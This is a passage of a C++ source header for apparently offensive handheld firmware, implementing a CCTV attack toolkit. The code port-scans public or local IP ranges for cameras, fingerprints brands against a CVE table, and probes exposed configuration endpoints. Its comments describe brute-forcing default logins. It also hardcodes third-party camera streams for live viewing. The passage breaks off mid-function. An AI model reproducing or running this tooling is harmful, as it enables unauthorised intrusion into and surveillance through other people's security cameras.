#pragma once
// CCTV Toolkit - faithful port of V1 scanCCTVCameras() and its pipeline
// (EvilCardputer-v-1-5-9.ino: processCCTVHost grep 27107, scanCameraPorts 26043,
// isCamera 26593, fingerprintCamera 26459, findLoginPages 26101, testDefaultCreds
// 26180, detectStreams 26792, scanCCTV_SpyDectection 28443). The earlier V2 draft
// had collapsed this to a bare RTSP OPTIONS probe on 554/8554; this restores the
// full recon pipeline:
//   - WAN single-IP target (IP entry), LAN /24 sweep, and from-SD file list,
//   - camera port scan (extended V1 port table),
//   - brand/CVE fingerprint (HTTP Server header + RTSP Server + per-brand probes),
//   - login-page discovery, default-credential brute (Basic auth) from the SD
//     seed /evil/CCTV/CCTV_credentials.txt,
//   - RTSP (OPTIONS/DESCRIBE+SDP) and HTTP MJPEG stream detection,
//   - per-host report to /evil/CCTV/CCTV_scan.txt + live stream list
//     /evil/CCTV/CCTV_live.txt,
//   - WiFi spycam detector (SSID/OUI heuristics + beep),
//   - on-device MJPEG live viewer (faithful port of V1 mjpegViewerFS /
//     runCCTV_MJPEGViewer, ino:27270-28200): loads the saved stream list, the
//     stream/resolution/compression selection menu (RES_LIST + buildUrl +
//     COMP_MIN/MAX), connects to the camera, parses multipart/x-mixed-replace,
//     extracts each JPEG frame into a RAM buffer and renders it through the
//     Display facade's drawJpg(buf,len) primitive. The earlier V2 draft deferred
//     this ("no JPEG prim."), but the facade DOES expose drawJpg from memory.
// Device-agnostic: screen via the Display facade, input via board(), SD via
// storage().
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <HTTPClient.h>
#include <esp_wifi.h>
#include <esp_system.h>
#include <esp_heap_caps.h>   // PSRAM frame buffer for the high-res MJPEG viewer
#include <esp_netif.h>
#include <esp_netif_net_stack.h>
#include <vector>
#include <initializer_list>
#include "../../core/module.h"
#include "../../core/board.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"   // responsive layout helpers (lay::)
#include "../../core/kernel.h"   // kernelLaunchArg(): serial `mjpeg <idx|url>` jumps into the viewer
#include "../net/arpsweep.h"

// --- shared narrow-panel text clamp (defined once per TU) --------------------------
// On >=240px panels returns the string unchanged (byte-identical on Cardputer/Core2/...);
// only on a narrower panel (AWOK Mini 128) is it truncated to fit [x .. width-margin].
#ifndef EVIL_UI_FIT_HELPERS
#define EVIL_UI_FIT_HELPERS
namespace evil { namespace uifit {
inline String clampX(Display& d, String s, int x, int margin = 2) {
  if (d.width() >= 240) return s;
  int avail = d.width() - x - margin;
  while (s.length() && d.textWidth(s.c_str()) > avail) s.remove(s.length() - 1);
  return s;
}
}}  // namespace evil::uifit
#endif

namespace evil {

namespace cctv_detail {

// Extended camera port table (V1 cameraPorts).
static const uint16_t cameraPorts[] = {
  80, 81, 82, 83, 84, 85, 86, 87, 88, 89,
  443, 8080, 8443, 8000,
  8001, 8002, 8003, 8004, 8005, 8006, 8007, 8008, 8009, 8010,
  8081, 8082, 8083, 8084, 8085, 8086, 8087, 8088, 8089,
  8090, 8091, 8092, 8093, 8094, 8095, 8096, 8097, 8098, 8099,
  8100, 8101, 8102, 8103, 8104,
  7001, 8999, 9000, 9001, 9002, 10000,
  8181, 5001, 50000, 8880, 8889, 3001,
  554, 8554, 10554, 1554, 2554, 3554, 4554, 5554, 6554, 7554, 9554,
  1935, 1936, 1937, 1938, 1939,
  3702,
  37777, 5000
};
static const size_t NB_CAMERA_PORTS = sizeof(cameraPorts) / sizeof(cameraPorts[0]);

static const char* const cameraPaths[] = {
  "/", "/1", "/admin", "/login", "/viewer", "/webadmin", "/video", "/stream", "/live",
  "/snapshot", "/onvif-http/snapshot", "/system.ini", "/config", "/setup", "/cgi-bin/",
  "/api/", "/camera", "/img/main.cgi", "/index.html", "/onvif/device_service", "/onvif/streaming",
  "/axis-cgi/mjpg/video.cgi", "/axis-cgi/com/ptz.cgi", "/axis-cgi/param.cgi",
  "/cgi-bin/snapshot.cgi", "/cgi-bin/hi3510/snap.cgi", "/videostream.cgi", "/mjpg/video.mjpg"
};
static const size_t NB_CAMERA_PATHS = sizeof(cameraPaths) / sizeof(cameraPaths[0]);

static const char* const httpStreamPaths[] = {
  "/axis-cgi/mjpg/video.cgi", "/mjpeg.cgi", "/video/mjpg.cgi", "/videostream.cgi",
  "/mjpg/video.mjpg", "/jpg/image.jpg", "/snapshot.cgi", "/image.jpg",
  "/cgi-bin/video.jpg", "/cgi-bin/viewer/video.jpg", "/SnapshotJPEG", "/cgi-bin/nphMotionJpeg",
  "/faststream.jpg", "/control/faststream.jpg", "/video", "/stream", "/stream.jpg",
  "/video.jpg", "/liveimg.cgi", "/now.jpg", "/image", "/oneshotimage.jpg",
  "/onvif/device_service", "/onvif/streaming"
};
static const size_t NB_HTTP_STREAM_PATHS = sizeof(httpStreamPaths) / sizeof(httpStreamPaths[0]);

static const char* const rtspPaths[] = {
  "/live", "/live.sdp", "/h264", "/h264.sdp", "/mpeg4", "/stream1", "/stream2", "/main", "/sub",
  "/1", "/ch0_0.264", "/Streaming/Channels/1", "/Streaming/Channels/101",
  "/onvif/streaming/channels/1", "/axis-media/media.amp", "/cam/realmonitor?channel=1&subtype=0"
};
static const size_t NB_RTSP_PATHS = sizeof(rtspPaths) / sizeof(rtspPaths[0]);

static const char* const camContentTypes[] = {
  "image/jpeg", "image/jpg", "image/pjpeg", "image/png", "image/gif", "multipart/x-mixed-replace",
  "video/mpeg", "video/mp4", "video/h264", "video/h265", "video/hevc", "video/3gpp", "video/webm",
  "video/ogg", "application/mp4", "application/sdp", "application/vnd.apple.mpegurl",
  "application/x-mpegurl", "application/octet-stream", "video/mp2t", "application/x-rtsp",
  // API/JSON/XML that sometimes carry stream URLs (V1 flags these as camera)
  "text/html", "application/json", "application/xml", "text/xml"
};
static const size_t NB_CT = sizeof(camContentTypes) / sizeof(camContentTypes[0]);

struct CVEEntry { const char* brand; const char* cve; };
static const CVEEntry cveDB[] = {
  // Hikvision
  {"hikvision","CVE-2021-36260"},{"hikvision","CVE-2017-7921"},
  {"hikvision","CVE-2021-31955"},{"hikvision","CVE-2021-31956"},
  {"hikvision","CVE-2021-31957"},{"hikvision","CVE-2021-31958"},
  {"hikvision","CVE-2021-31959"},{"hikvision","CVE-2021-31960"},
  {"hikvision","CVE-2021-31961"},{"hikvision","CVE-2021-31962"},
  {"hikvision","CVE-2021-31963"},{"hikvision","CVE-2021-31964"},
  {"hikvision","CVE-2024-29947"},{"hikvision","CVE-2024-29948"},
  {"hikvision","CVE-2024-29949"},{"hikvision","CVE-2024-47485"},
  {"hikvision","CVE-2024-47486"},{"hikvision","CVE-2024-47487"},
  // Dahua
  {"dahua","CVE-2021-33044"},{"dahua","CVE-2022-30563"},
  {"dahua","CVE-2021-33045"},{"dahua","CVE-2021-33046"},
  {"dahua","CVE-2021-33047"},{"dahua","CVE-2021-33048"},
  {"dahua","CVE-2021-33049"},{"dahua","CVE-2021-33050"},
  {"dahua","CVE-2021-33051"},{"dahua","CVE-2021-33052"},
  {"dahua","CVE-2021-33053"},{"dahua","CVE-2021-33054"},
  {"dahua","CVE-2025-31700"},{"dahua","CVE-2024-13130"},
  // Axis
  {"axis","CVE-2018-10660"},{"axis","CVE-2020-29550"},{"axis","CVE-2020-29551"},
  {"axis","CVE-2020-29552"},{"axis","CVE-2020-29553"},{"axis","CVE-2020-29554"},
  {"axis","CVE-2020-29555"},{"axis","CVE-2020-29556"},{"axis","CVE-2020-29557"},
  {"axis","CVE-2020-29558"},{"axis","CVE-2020-29559"},{"axis","CVE-2020-29560"},
  {"axis","CVE-2024-7696"},{"axis","CVE-2024-6749"},
  {"axis","CVE-2024-6831"},{"axis","CVE-2023-21406"},
  {"axis","CVE-2023-5800"},
  // Bosch
  {"bosch","CVE-2023-39509"},{"bosch","CVE-2024-33618"},
  {"bosch","CVE-2019-6957"},{"bosch","CVE-2019-6958"},
  {"bosch","CVE-2018-20299"},
  // Samsung / Hanwha Vision
  {"samsung","CVE-2023-5747"},{"samsung","CVE-2023-5037"},
  {"samsung","CVE-2023-5038"},{"samsung","CVE-2024-41882"},
  {"samsung","CVE-2024-41883"},{"samsung","CVE-2024-41884"},
  {"samsung","CVE-2024-41885"},{"samsung","CVE-2024-41886"},
  {"samsung","CVE-2024-41887"},{"samsung","CVE-2023-6095"},
  {"samsung","CVE-2023-6096"},
  // Panasonic
  {"panasonic","CVE-2020-29193"},{"panasonic","CVE-2020-29194"},
  {"panasonic","CVE-2022-4621"},
  // Vivotek
  {"vivotek","CVE-2024-26548"},{"vivotek","CVE-2019-10256"},
  {"vivotek","CVE-2019-14457"},{"vivotek","CVE-2019-14458"},
  // Sony
  {"sony","CVE-2018-3937"},{"sony","CVE-2018-3938"},
  // CP Plus
  {"cp plus","CVE-2023-3704"},{"cp plus","CVE-2023-3705"},
  {"cp plus","CVE-2024-3434"}
};
static const size_t NB_CVE = sizeof(cveDB) / sizeof(cveDB[0]);

// Spycam detector tables (V1 HC_* lists).
static const char* const spySsid[] = {
  "IPCAM","IPCAM_","IPC-","IPC_","PV-","MATECAM_X1","WIFICAMERA","HDCAM","HDWIFICAM",
  "CAMP2P","P2P_","ICAM","NETCAM","GW_IPC","FLOCK","PENGUIN","PIGVISION","FS_"
};
static const size_t NB_SPY_SSID = sizeof(spySsid) / sizeof(spySsid[0]);
static const char* const spyOui[] = {
  "10:A4:BE","0C:8C:24","74:EE:2A","94:BA:06","14:6B:9C","28:F3:66","20:F4:1B","34:7D:E4",
  "D4:B7:61","40:24:B2","18:EF:3A","30:88:41","4C:24:CE","50:E4:78","60:1D:9D","70:C9:12",
  "B4:61:E9","0C:CD:B4","98:D8:63","F0:FE:6B","D4:27:87","E8:FD:F8",
  "AA:BB:CC","DD:EE:FF","11:22:33"
};
static const size_t NB_SPY_OUI = sizeof(spyOui) / sizeof(spyOui[0]);

// ---- MJPEG viewer (V1 ino:27270-28200) ----
// Proposed resolutions + compression bounds (V1 RES_LIST / COMP_MIN / COMP_MAX).
// The high-res entries are offered ONLY on boards with PSRAM (big frame buffer in SPIRAM);
// no-PSRAM boards see just the first RES_COUNT_BASE (160/320) that fit internal RAM.
static const char* const RES_LIST[] = { "160x120", "320x240", "640x480", "800x600", "1280x720" };
static const int RES_COUNT      = 5;   // full list (PSRAM boards)
static const int RES_COUNT_BASE = 2;   // no-PSRAM: only 160x120 / 320x240
static const int COMP_MIN   = 0;
static const int COMP_MAX   = 90;
// Network / IO timeouts (V1 constants, verbatim).
static const uint32_t CONNECT_TO_MS             = 3000;  // TCP connect (was 8000: an 8s block with no input poll read as a freeze)
static const uint32_t READ_CHUNK_DEADLINE_MS    = 4000;  // per-chunk read deadline
static const uint32_t STREAM_READY_TIMEOUT_MS   = 5000;  // handshake/headers budget
static const uint32_t STREAM_NO_DATA_TIMEOUT_MS = 5000;  // no-data watchdog -> reconnect
// #70: a camera that connects but never yields a valid frame (user's "Golf Castell")
// kept the viewer in an endless "Reconnexion..." loop. Give up and return to the
// camera menu after this many dead reconnects when NO frame has ever decoded. A
// camera that renders at least one frame resets the counter, so a working-but-flaky
// stream is never killed.
static const int      STREAM_MAX_DEAD_RECONNECTS = 4;
static const size_t   IO_CHUNK                  = 3840;
// V1 capped a frame at 512KB while spooling to SD. The V2 viewer decodes from a
// single RAM buffer on a no-PSRAM board (~100K free), so the cap is tightened to
// 48KB: comfortably above a 320x240 MJPEG frame, oversize frames are dropped.
static const uint32_t MJPEG_FRAME_DEADLINE_MS = 8000;    // whole-frame time budget
static const int      TOPBAR_H = 12;

// One camera stream from the saved list (V1 StreamItem: display name + base URL).
struct StreamItem { String name; String base; };

// Compiled fallback list (V1 k_fallback_streams), used when the SD list is
// missing/empty so the viewer still has public MJPEG targets to show.
// #70: "remettre le set de base, enlever ceux qui ne repondent pas". Liste = set V1 d'origine,
// mais les 5 injoignables (2026-12-02: Algonquin=refus, WSEiP/ZV Noordwijk/Larimer County/Caban
// =timeout, aucune reponse HTTP) ont ete retirees. Restent 7 flux publics MJPEG qui repondent 200.
static const StreamItem k_fallback_streams[] = {
  { "Golf Atlantide",    "http://camera.golfatlantide.com:8081/mjpg/video.mjpg" },
  { "Montain view",      "http://77.222.181.11:8080/mjpg/video.mjpg" },
  { "Hotel",             "http://85.196.146.82:3337/mjpg/video.mjpg" },
  { "Brandts Mine",      "http://brandts.mine.nu:84/mjpg/video.mjpg" },
  { "Mynetname",         "http://e1480d3b88f7.sn.mynetname.net:90/mjpg/video.mjpg" },
  { "Fowilh",            "http://fowilh.dynalias.com:1258/mjpg/video.mjpg" },
  { "Sebewaing Skycam",  "http://skycam.sebewainggigvillage.com/mjpg/video.mjpg" }
};
static const size_t NB_FALLBACK = sizeof(k_fallback_streams) / sizeof(k_fallback_streams[0]);

// Abortable DNS resolution for the MJPEG viewer. NetworkClient::connect(host,...)
// resolves the hostname with a synchronous lwip_getaddrinfo that IGNORES the
// timeout argument (the timeout only bounds the TCP connect that follows), so a
// dead or slow DNS server froze the viewer for the full lwip DNS timeout (up to
// ~14s) with no input poll and no watchdog feed, and the reconnect loop re-ran
// that lookup every iteration: "des fois ca reste bloque en stream connect, rien
// ne repond, oblige de reboot". We run the blocking resolve in a transient task
// and watch it from the viewer, so BACK stays live and the wait is bounded. The
// gen counter makes a task whose viewer has already walked away a silent no-op.
struct MjDnsJob { char host[128]; IPAddress ip; volatile bool done; volatile bool ok; volatile uint32_t gen; };
static MjDnsJob g_mjDns;
static void mjDnsTask(void* arg) {
  (void)arg;
  uint32_t myGen = g_mjDns.gen;
  IPAddress r((uint32_t)0);
  bool ok = WiFi.hostByName(g_mjDns.host, r);   // synchronous; returns when lwip DNS settles
  if (g_mjDns.gen == myGen) { g_mjDns.ip = r; g_mjDns.ok = ok; g_mjDns.done = true; }
  vTaskDelete(NULL);
}

}  // namespace cctv_detail

class CctvToolkitModule : public Module {
 public:
  const char* name() const override { return "CCTV Toolkit"; }
  bool        needsNetHeap() const override { return true; }   // HTTPS camera probes: free heap for the TLS handshake (MJPEG frames draw direct anyway)
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 18; }

  bool enter(Context& ctx) override {
    (void)ctx;
    radio().acquire(Radio::WIFI);
    // acquire() already (re)starts the STA link from the saved creds when it is down; a second
    // WiFi.begin() here restarted an association in progress ("sta is connecting, cannot set
    // config") and dropped the link kept up since boot.
    started_ = false;
    // Serial `mjpeg <idx|url>` reaches us as a launch arg (kernel.cpp maps it to
    // CCTV Toolkit; `mjpeg_list` and a bare launch both arrive empty). Non-empty
    // => jump straight into the viewer on that target (V1 mjpegSerialView).
    launchArg_ = kernelLaunchArg();
    launchArg_.trim();
    return true;
  }

  Tick loop(Context& ctx) override {
    if (!started_) {
      started_ = true;
      if (launchArg_.length()) runDirectViewer(ctx.display, launchArg_);  // mjpeg <idx|url>
      else                     menuLoop(ctx.display);                      // GUI / mjpeg_list
      return Tick::DONE;
    }
    return Tick::DONE;
  }

  void exit(Context& ctx) override { (void)ctx; if (board().input) board().input->setTextMode(false); radio().release(); }   // keep the STA link; arbiter decides

 private:
  bool started_ = false;
  String launchArg_;
  bool scanFromSD_ = false;   // V1 g_scanFromSD: auto-skip RTSP false-positive popup
  static constexpr const char* CCTV_DIR   = "/evil/CCTV";
  static constexpr const char* IP_FILE    = "/evil/CCTV/CCTV_IP.txt";
  static constexpr const char* CREDS_FILE = "/evil/CCTV/CCTV_credentials.txt";
  static constexpr const char* SCAN_FILE  = "/evil/CCTV/CCTV_scan.txt";
  static constexpr const char* LIVE_FILE  = "/evil/CCTV/CCTV_live.txt";

  // per-host UI/report state
  IPAddress curIp_;
  String    phase_;
  std::vector<String> log_;
  String    report_;
  std::vector<String> loginCandidates_;

  // ---- input (blocking) ----
  Nav waitNav() { Input* in = board().input; for (;;) { in->update(); Nav n = in->next(); if (n != Nav::NONE) return n; delay(8); } }
  bool backPressed() { Input* in = board().input; in->update(); Nav n = in->next(); return n == Nav::BACK || n == Nav::SELECT; }  // V1: abort = KEY_ENTER || KEY_BACKSPACE

  // ---- UI ----
  void drawHeader(Display& d) {
    int th = d.fontHeight();
    d.fillRect(0, 0, d.width(), th * 3 + lay::px(d, 4), color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(0, 0, "CCTV ToolKit");
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d)); d.text(0, th + lay::px(d, 1), uifit::clampX(d, "Target: " + curIp_.toString(), 0).c_str());
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(0, (th + lay::px(d, 1)) * 2, uifit::clampX(d, "Phase: " + phase_, 0).c_str());
  }
  void drawContent(Display& d) {
    int th = d.fontHeight(); int top = th * 3 + lay::px(d, 6);
    d.fillRect(0, top, d.width(), d.height() - top, color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
    int lh = d.fontHeight(); int maxLines = (d.height() - top) / lh; if (maxLines < 1) maxLines = 1;
    int n = (int)log_.size(); int start = n > maxLines ? n - maxLines : 0;
    int logCols = lay::fit(40, (int)d.width() / 6);
    for (int i = start; i < n; i++) { String s = log_[i]; if ((int)s.length() > logCols) s = s.substring(0, logCols); d.text(0, top + (i - start) * lh, s.c_str()); }
    d.flush();
  }
  void uiRefresh(Display& d) { drawHeader(d); drawContent(d); }
  void uiBeginHost(Display& d, const IPAddress& ip) { curIp_ = ip; phase_ = "Starting..."; log_.clear(); report_ = ""; loginCandidates_.clear(); uiRefresh(d); }
  void uiPhase(Display& d, const String& p) { phase_ = p; uiRefresh(d); }
  void uiReportOnly(const String& l) { report_ += l + "\n"; }
  void uiAppend(Display& d, const String& l, bool toReport = true) {
    log_.push_back(l); if (toReport) report_ += l + "\n"; drawContent(d);
  }
  void msg(Display& d, const char* l1, const char* l2 = nullptr, Color c = color::White) {
    d.clear(color::Black); d.setText(c, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 30), l1);
    if (l2) { d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 54), l2); } d.flush();
  }
  void waitAndReturn(Display& d, const char* l) { msg(d, l, "Press any key", color::Cyan); waitNav(); }

  // V1 confirmPopup: centered multi-line message, green "Y" / red "N" at y=110.
  bool confirmPopup(Display& d, const String& message) {
    d.clear(color::Black);
    // draw message lines centered near mid-screen (V1 cursor height/2)
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    int y = d.height() / 2;
    int start = 0;
    while (start <= (int)message.length()) {
      int nl = message.indexOf('\n', start);
      String line = (nl < 0) ? message.substring(start) : message.substring(start, nl);
      line = uifit::clampX(d, line, 0);           // narrow: keep each line on-screen
      int w = (d.width() < 240) ? d.textWidth(line.c_str()) : (int)line.length() * lay::px(d, 9);   // measure real width on narrow; V1 ~9px/char on >=240
      int sx = (d.width() - w) / 2; if (sx < 0) sx = 0;
      d.text(sx, y, line.c_str());
      y += d.fontHeight();
      if (nl < 0) break; start = nl + 1;
    }
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 60), d.height() - lay::px(d, 25), "Y");
    d.setText(color::Red,   color::Black, lay::title(d)); d.text(d.width() - lay::px(d, 60), d.height() - lay::px(d, 25), "N");
    d.flush();
    Input* in = board().input;
    in->setConfirmMode(true);   // touch: tap the "Y" (left) / "N" (right) half to answer
    for (;;) {
      in->update();
      char c = in->nextChar();
      if (c == 'y' || c == 'Y') { in->setConfirmMode(false); return true; }
      if (c == 'n' || c == 'N') { in->setConfirmMode(false); return false; }
      Nav n = in->next();
      if (n == Nav::LEFT  || n == Nav::SELECT) { in->setConfirmMode(false); return true; }
      if (n == Nav::RIGHT || n == Nav::BACK)   { in->setConfirmMode(false); return false; }
      delay(8);
    }
  }

  // V1 showIpInfo: OSINT/GeoIP via ipinfo.io for public IPs only; appends
  // "Geo: city, country". Manual JSON scrape (no ArduinoJson dependency).
  static String jsonStr(const String& json, const char* key) {
    String pat = String("\"") + key + "\"";
    int k = json.indexOf(pat); if (k < 0) return "";
    int c = json.indexOf(':', k + pat.length()); if (c < 0) return "";
    int q1 = json.indexOf('"', c + 1); if (q1 < 0) return "";
    int q2 = json.indexOf('"', q1 + 1); if (q2 < 0) return "";
    return json.substring(q1 + 1, q2);
  }
  void showIpInfo(Display& d, const String& publicIp) {
    if (publicIp.startsWith("10.") || publicIp.startsWith("192.168.")) return;  // private
    WiFiClientSecure tls; tls.setInsecure();
    HTTPClient http; http.setTimeout(3000);
    http.begin(tls, "https://ipinfo.io/" + publicIp + "/json");
    int code = http.GET();
    if (code == 200) {
      String body = http.getString();
      String city = jsonStr(body, "city"); if (!city.length()) city = "?";
      String country = jsonStr(body, "country"); if (!country.length()) country = "?";
      uiAppend(d, "Geo: " + city + ", " + country);
    }
    http.end();
  }

  // ---- port / proto helpers (V1) ----
  static bool isHttpsPort(uint16_t p) { return p == 443 || p == 8443 || p == 8444; }
  static const char* protoFromPort(uint16_t p) { return isHttpsPort(p) ? "https" : "http"; }
  static bool isHttpLikePort(uint16_t p) {
    switch (p) {
      case 554: case 8554: case 10554: case 1554: case 2554:
      case 3554: case 4554: case 5554: case 6554: case 7554: case 9554:
      case 1935: case 1936: case 1937: case 1938: case 1939:
      case 3702: case 37777: return false;
    }
    return true;
  }
  static bool isRtspPort(uint16_t p) {
    return p == 554 || p == 8554 || p == 10554 || p == 1554 || p == 2554 ||
           p == 3554 || p == 4554 || p == 5554 || p == 6554 || p == 7554 || p == 9554;
  }
  bool isPortOpen(IPAddress ip, uint16_t port, uint32_t tout = 750) {
    WiFiClient c; bool ok = c.connect(ip, port, tout); if (ok) c.stop(); return ok;
  }

  void httpBeginAuto(HTTPClient& http, WiFiClient& cli, WiFiClientSecure& tls, const String& url) {
    if (url.startsWith("https://")) { tls.setInsecure(); http.begin(tls, url); }
    else http.begin(cli, url);
    http.setTimeout(500);
    http.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
    http.addHeader("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/118.0.0.0 Safari/537.36");
  }

  // GET with Server header + first 512 bytes of body.
  bool httpRequest(IPAddress ip, uint16_t port, const char* path, String& server, String& body) {
    HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
    String url = String(protoFromPort(port)) + "://" + ip.toString() + ":" + port + path;
    httpBeginAuto(http, cli, tls, url);
    const char* hdrKeys[] = {"Server"}; http.collectHeaders(hdrKeys, 1);
    int code = http.GET();
    if (code < 0) { http.end(); return false; }
    server = http.header("Server");
    body = "";
    Stream* s = http.getStreamPtr(); uint32_t t0 = millis();
    while (s->available() == 0 && millis() - t0 < 300) delay(10);
    while (s->available() && body.length() < 512) body += (char)s->read();
    http.end();
    return true;
  }

  // ---- CVE ----
  int countCVEs(const String& brand) {
    int n = 0; for (size_t i = 0; i < cctv_detail::NB_CVE; ++i) if (brand.equalsIgnoreCase(cctv_detail::cveDB[i].brand)) ++n; return n;
  }
  void lookupCVEs(Display& d, const String& brand) {
    for (size_t i = 0; i < cctv_detail::NB_CVE; ++i)
      if (brand.equalsIgnoreCase(cctv_detail::cveDB[i].brand)) uiReportOnly(String("CVE ") + cctv_detail::cveDB[i].cve);
  }

  static bool headerContainsAny(const String& hdrLow, std::initializer_list<const char*> keys) {
    for (const char* k : keys) if (hdrLow.indexOf(k) >= 0) return true; return false;
  }

  // V1 normalizeRtspBrandFromServer: clean brand name from RTSP "Server:" header.
  static String normalizeRtspBrandFromServer(const String& srvRaw) {
    String s = srvRaw; s.trim();
    String low = s; low.toLowerCase();
    if (low.indexOf("hipcam")       >= 0) return "Hipcam";
    if (low.indexOf("tvt")          >= 0) return "TVT";
    if (low.indexOf("ubnt")         >= 0 || low.indexOf("ubiquiti") >= 0) return "Ubiquiti";
    if (low.indexOf("gstreamer")    >= 0) return "GStreamer";
    if (low.indexOf("h264dvr")      >= 0) return "H264DVR";
    if (low.indexOf("rtprtspflyer") >= 0) return "RtpRtspFlyer";
    if (low.indexOf("rtsp server")  >= 0 || low.indexOf("rtsp") >= 0) return "RTSP";
    return s.length() ? s : "RTSP";
  }

  // ---- port scan (V1 scanCameraPorts) ----
  std::vector<uint16_t> scanCameraPorts(Display& d, IPAddress ip) {
    uiPhase(d, "Port scan");
    std::vector<uint16_t> open; String openList;
    for (size_t i = 0; i < cctv_detail::NB_CAMERA_PORTS; ++i) {
      uint16_t p = cctv_detail::cameraPorts[i];
      if (isPortOpen(ip, p, 750)) {
        open.push_back(p);
        if (openList.length()) openList += ","; openList += String(p);
        uiAppend(d, "Open port: " + String(p), false);
      }
      if (backPressed()) break;
      delay(6);
    }
    uiAppend(d, open.empty() ? "Open ports: none" : ("Ports: " + openList));
    return open;
  }

  // ---- camera detection (V1 isCamera: HTTP Server header + RTSP OPTIONS) ----
  bool isCamera(Display& d, IPAddress ip, const std::vector<uint16_t>& ports, String& brandOut) {
    uiPhase(d, "Detecting camera");
    for (uint16_t p : ports) {
      String server, body;
      if (isHttpLikePort(p) && httpRequest(ip, p, "/", server, body)) {
        String ls = server; ls.toLowerCase(); String lb = body; lb.toLowerCase();
        if (server.length()) uiReportOnly("[SERVER] HTTP " + ip.toString() + ":" + String(p) + " " + server);
        if (headerContainsAny(ls, {"hikvision","dvr","nvr"})) { brandOut = "Hikvision"; return true; }
        if (headerContainsAny(ls, {"dahua"}))                 { brandOut = "Dahua"; return true; }
        if (headerContainsAny(ls, {"axis"}))                  { brandOut = "Axis"; return true; }
        if (headerContainsAny(ls, {"sony","ipela"}))          { brandOut = "Sony"; return true; }
        if (headerContainsAny(ls, {"bosch"}))                 { brandOut = "Bosch"; return true; }
        if (headerContainsAny(ls, {"samsung","techwin"}))     { brandOut = "Samsung"; return true; }
        if (headerContainsAny(ls, {"panasonic"}))             { brandOut = "Panasonic"; return true; }
        if (headerContainsAny(ls, {"vivotek"}))               { brandOut = "Vivotek"; return true; }
        if (lb.indexOf("cp plus") >= 0 || lb.indexOf("cp-plus") >= 0 || lb.indexOf("cpplus") >= 0) { brandOut = "CP Plus"; return true; }
        if (headerContainsAny(ls, {"camera","webcam","surveillance","ip camera","network camera","dvr","nvr","recorder"}) ||
            lb.indexOf("camera") >= 0 || lb.indexOf("webcam") >= 0 || lb.indexOf("surveillance") >= 0 ||
            lb.indexOf("stream") >= 0 || lb.indexOf("video") >= 0) { brandOut = "Unknown cam"; return true; }
      }
      if (isRtspPort(p)) {
        // V1: known RTSP server-name table + command-list gating (no blind match).
        static const char* const rtspServerNames[] = {
          "H264DVR", "Hipcam RealServer", "TVT RTSP Server", "GStreamer RTSP server",
          "UBNT Streaming Server", "RtpRtspFlyer", "RTSP Server"
        };
        static const char* const rtspCommands[] = {
          "OPTIONS", "DESCRIBE", "PLAY", "PAUSE", "SETUP", "TEARDOWN",
          "SET_PARAMETER", "GET_PARAMETER"
        };
        WiFiClient c;
        if (c.connect(ip, p, 1000)) {
          c.printf("OPTIONS rtsp://%s:%u/ RTSP/1.0\r\nCSeq: 1\r\n\r\n", ip.toString().c_str(), p);
          uint32_t t0 = millis();
          while (c.connected() && millis() - t0 < 500) {
            while (c.available() && millis() - t0 < 500) {
              evilWdtFeed();
              String line = c.readStringUntil('\n'); line.trim(); String low = line; low.toLowerCase();
              if (low.startsWith("server:")) {
                String srv = line.substring(line.indexOf(':') + 1); srv.trim();
                uiReportOnly("[SERVER] RTSP " + ip.toString() + ":" + String(p) + " " + srv);
                String srvLow = srv; srvLow.toLowerCase();
                bool matched = false;
                for (const char* nm : rtspServerNames) { String ref = nm; ref.toLowerCase(); if (srvLow.indexOf(ref) >= 0) { matched = true; break; } }
                if (!matched && srvLow.indexOf("rtsp") >= 0) matched = true;
                if (matched) {
                  String norm = normalizeRtspBrandFromServer(srv);
                  brandOut = norm;
                  uiAppend(d, "Type: " + srv);
                  uiReportOnly("[BRAND] " + norm);
                  c.stop(); return true;
                }
              }
              if (low.startsWith("public:")) {
                String pub = line.substring(line.indexOf(':') + 1); pub.trim();
                String pubLow = pub; pubLow.toLowerCase();
                for (const char* cmd : rtspCommands) {
                  String cl = cmd; cl.toLowerCase();
                  if (pubLow.indexOf(cl) >= 0) {
                    uiAppend(d, "Type: Camera (RTSP Public: " + String(cmd) + ")");
                    brandOut = "RTSP Camera"; c.stop(); return true;
                  }
                }
              }
              if (backPressed()) { c.stop(); return false; }
            }
          }
          c.stop();
        }
      }
      if (backPressed()) return false;
    }
    return false;
  }

  // ---- per-brand fingerprint routines (V1 fingerprintHikvision/Dahua/Axis/CPPlus/Generic) ----
  bool getOk(IPAddress ip, uint16_t p, const char* ep, String* bodyOut = nullptr) {
    HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
    String url = String(protoFromPort(p)) + "://" + ip.toString() + ":" + String(p) + ep;
    httpBeginAuto(http, cli, tls, url);
    int code = http.GET();
    bool ok = (code == 200);
    if (ok && bodyOut) *bodyOut = http.getString();
    http.end();
    return ok;
  }
  bool fingerprintHikvision(IPAddress ip, uint16_t p) {
    String xml;
    if (getOk(ip, p, "/ISAPI/System/deviceInfo", &xml)) {
      int pos = xml.indexOf("<model>");
      if (pos >= 0) { String model = xml.substring(pos + 7, xml.indexOf("</model>", pos)); uiReportOnly("Model " + model); }
      return true;
    }
    if (getOk(ip, p, "/System/configurationFile")) return true;
    return false;
  }
  bool fingerprintDahua(IPAddress ip, uint16_t p)  { return getOk(ip, p, "/cgi-bin/magicBox.cgi?action=getSystemInfo"); }
  bool fingerprintAxis(IPAddress ip, uint16_t p)   { return getOk(ip, p, "/axis-cgi/admin/param.cgi?action=list"); }
  bool fingerprintCPPlus(IPAddress ip, uint16_t p) {
